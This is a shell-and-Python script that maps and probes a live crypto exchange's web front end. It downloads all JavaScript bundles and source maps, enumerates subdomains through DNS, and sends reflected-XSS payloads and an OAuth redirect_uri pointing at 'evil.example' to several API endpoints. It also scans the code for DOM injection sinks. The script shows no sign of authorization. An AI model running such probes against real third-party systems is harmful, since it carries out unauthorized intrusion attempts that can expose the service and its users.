#!/bin/bash
set -u
OUT=/tmp/out; rm -rf "$OUT"; mkdir -p "$OUT/assets" "$OUT/pages" "$OUT/api2" "$OUT/dns" "$OUT/maps" "$OUT/hdr"
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
echo "### START $(date -u +%FT%TZ)"
# 1) all assets listed in main bundle
python3 - <<'PY'
import re,os,subprocess,urllib.parse
OUT='/tmp/out/assets'; UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
def get(url, path):
    r=subprocess.run(['curl','-sS','-L','-m','45','--compressed','-A',UA,'-D',path+'.hdr','-o',path,'-w','%{http_code} %{size_download}',url],capture_output=True,text=True)
    return r.stdout.strip()
main='/tmp/main.js'
os.makedirs(OUT,exist_ok=True)
get('https://exchange.synthetix.io/assets/main-Dbg1eL4B.js', main)
s=open(main,errors='ignore').read()
names=sorted(set(re.findall(r'assets/[A-Za-z0-9_.@-]+\.(?:js|css)', s)))
print('listed',len(names))
queue=list(names); seen=set()
n=0
while queue and n < 260:
    rel=queue.pop(0)
    if rel in seen: continue
    seen.add(rel); n+=1
    p=os.path.join(OUT, rel.replace('/','_')[:150])
    st=get('https://exchange.synthetix.io/'+rel, p)
    if not st.startswith('200'): print('MISS',rel,st); continue
    if os.path.getsize(p)>6*1024*1024: continue
    try: data=open(p,errors='ignore').read()
    except: continue
    for m in re.findall(r'assets/[A-Za-z0-9_.@-]+\.(?:js|css)', data):
        if m not in seen and m not in queue and len(queue)<300: queue.append(m)
print('fetched',n)
# source maps for biggest
for rel in ['assets/main-Dbg1eL4B.js.map','assets/dynamic-core-BZfsxm9K.js.map','assets/dynamic-ethereum-B9GS_ARN.js.map','assets/index-CtULfiAR.js.map','assets/DepositProxy-AagOvV_E.js.map']:
    p='/tmp/out/maps/'+rel.replace('/','_')
    print('MAP',rel,get('https://exchange.synthetix.io/'+rel,p))
PY
# 2) synthetix.io sitemap + pages
for u in https://synthetix.io/sitemap-index.xml https://synthetix.io/sitemap-0.xml https://synthetix.io/sitemap.xml https://synthetix.io/robots.txt https://synthetix.io/.well-known/security.txt https://www.synthetix.io/robots.txt https://governance.synthetix.io/robots.txt https://governance.synthetix.io/.well-known/security.txt https://exchange.synthetix.io/.well-known/security.txt https://exchange.synthetix.io/robots.txt https://exchange.synthetix.io/sitemap.xml; do
  n=$(echo "$u" | sed 's#https://##; s#[/.]#_#g'); curl -sS -L -m 30 --compressed -A "$UA" -D "$OUT/hdr/$n.hdr" -o "$OUT/pages/$n.body" -w "$n %{http_code} %{size_download} %{content_type}\n" "$u" 2>&1 || true
done
# parse sitemaps and fetch up to 40 synth pages
python3 - <<'PY'
import re,os,subprocess
OUT='/tmp/out/pages'; UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
locs=[]
for f in os.listdir(OUT):
    if 'sitemap' in f and f.endswith('.body'):
        try: locs+=re.findall(r'<loc>([^<]+)</loc>', open(os.path.join(OUT,f),errors='ignore').read())
        except: pass
locs=[l for l in locs if l.startswith('https://synthetix.io') or l.startswith('https://www.synthetix.io')]
print('sitemap locs',len(locs))
for i,l in enumerate(locs[:45]):
    p=os.path.join(OUT,'page_%02d'%i)
    r=subprocess.run(['curl','-sS','-L','-m','30','--compressed','-A',UA,'-D',p+'.hdr','-o',p,'-w','%{http_code} %{size_download} %{content_type}','--max-redirs','3',l],capture_output=True,text=True)
    print(i,l,r.stdout.strip())
    open(p+'.url','w').write(l)
PY
# 3) DNS records via dns.google (Actions has internet)
python3 - <<'PY'
import json,subprocess,os
names=['synthetix.io','www.synthetix.io','governance.synthetix.io','exchange.synthetix.io','assets.synthetix.io','api.synthetix.io','docs.synthetix.io','developers.synthetix.io','papi.synthetix.io','stats.synthetix.io','staking.synthetix.io','support.synthetix.io','blog.synthetix.io','legacy.synthetix.io','alpha-exchange.synthetix.io','420.synthetix.io','testnet.synthetix.io','app.synthetix.io','swap.synthetix.io','status.synthetix.io','forum.synthetix.io','gov.synthetix.io']
out={}
for n in names:
    out[n]={}
    for t in ['A','CNAME','NS','TXT','MX']:
        r=subprocess.run(['curl','-sS','-m','15','https://dns.google/resolve?name=%s&type=%s'%(n,t)],capture_output=True,text=True)
        try: out[n][t]=json.loads(r.stdout)
        except: out[n][t]={'err':r.stdout[:200]}
json.dump(out, open('/tmp/out/dns/dns.json','w'), indent=1)
for n,v in out.items():
    ans=v.get('A',{}).get('Answer',[]); cn=v.get('CNAME',{}).get('Answer',[]); ns=v.get('NS',{}).get('Answer',[])
    print(n,'A',[a.get('data') for a in ans],'CNAME',[a.get('data') for a in cn],'NS',[a.get('data') for a in ns][:3])
PY
# 4) api probes 2
B=https://exchange.synthetix.io; UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
g(){ n=$1; u=$2; curl -sS -L -m 30 --compressed -A "$UA" -D "$OUT/api2/$n.hdr" -o "$OUT/api2/$n.body" -w "$n %{http_code} %{size_download} %{content_type} redir=%{redirect_url}\n" "$u" 2>&1 || true; }
g twitter_auth_validlook "$B/api/twitter/auth?address=0x0000000000000000000000000000000000000001&sub_account_id=1&session_address=0x0000000000000000000000000000000000000002&signature_r=0x01&signature_s=0x02&signature_v=27&expires_after=9999999999&redirect_uri=https%3A%2F%2Fexample.org%2Fcb"
g twitter_auth_evilredir "$B/api/twitter/auth?address=0x0000000000000000000000000000000000000001&redirect_uri=https%3A%2F%2Fevil.example%2Fcb"
g share_bad "$B/api/share-card?symbol=&side=long&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true&variant=mobile&timestamp=2026-01-01"
g share_svg "$B/api/share-card?symbol=BTC-USDT&side=long&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true&variant=svg&timestamp=2026-01-01"
g share_story "$B/api/share-card?symbol=BTC-USDT&side=long&leverage=10&pnlPercent=5&entryPrice=1&priceValue=2&isPositive=true&variant=story&timestamp=2026-01-01"
g referral_teammember "$B/api/referral-teammember?address=0x0000000000000000000000000000000000000000"
g referral_teams_x "$B/api/referral-teams?address=%3Cscript%3Ealert(1)%3C/script%3E"
g mkts_insights_btc2 "$B/api/market-insights?symbol=ETH-USDT"
g mkts_insights_q "$B/api/market-insights?symbol=BTC-USDT%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"
g p404_html "$B/api/%3Cscript%3Ealert(1)%3C/script%3E"
g root_xss "$B/%3Cscript%3Ealert(1)%3C/script%3E"
g root_quote "$B/%22%3E%3Cimg%20src=x%20onerror=alert(1)%3E"
for p in /api /api/ /api/v0 /api/health /api/config /api/version /api/v1 /api/docs /api/openapi.json /api/swagger.json; do g "misc$(echo $p|tr '/' '_')" "$B$p"; done
# 5) inspect assets for sinks and print summary
python3 - <<'PY'
import re,os,json
D='/tmp/out/assets'; rep=[]
sinks=['dangerouslySetInnerHTML','innerHTML','outerHTML','document.write','eval(','new Function(','postMessage','window.open','location.href','location.replace','location.assign','javascript:','srcdoc']
for f in sorted(os.listdir(D)):
    if f.endswith('.hdr'): continue
    s=open(os.path.join(D,f),errors='ignore').read()
    hits={k:len(re.findall(re.escape(k), s)) for k in sinks}
    hits={k:v for k,v in hits.items() if v}
    urls=sorted(set(re.findall(r'https://[A-Za-z0-9._-]+', s)))
    if hits: rep.append({'file':f,'size':len(s),'hits':hits,'urls':urls[:25]})
json.dump(rep, open('/tmp/out/assets_summary.json','w'), indent=1)
print('assets with sinks',len(rep))
PY
echo "### DONE $(date -u +%FT%TZ)"
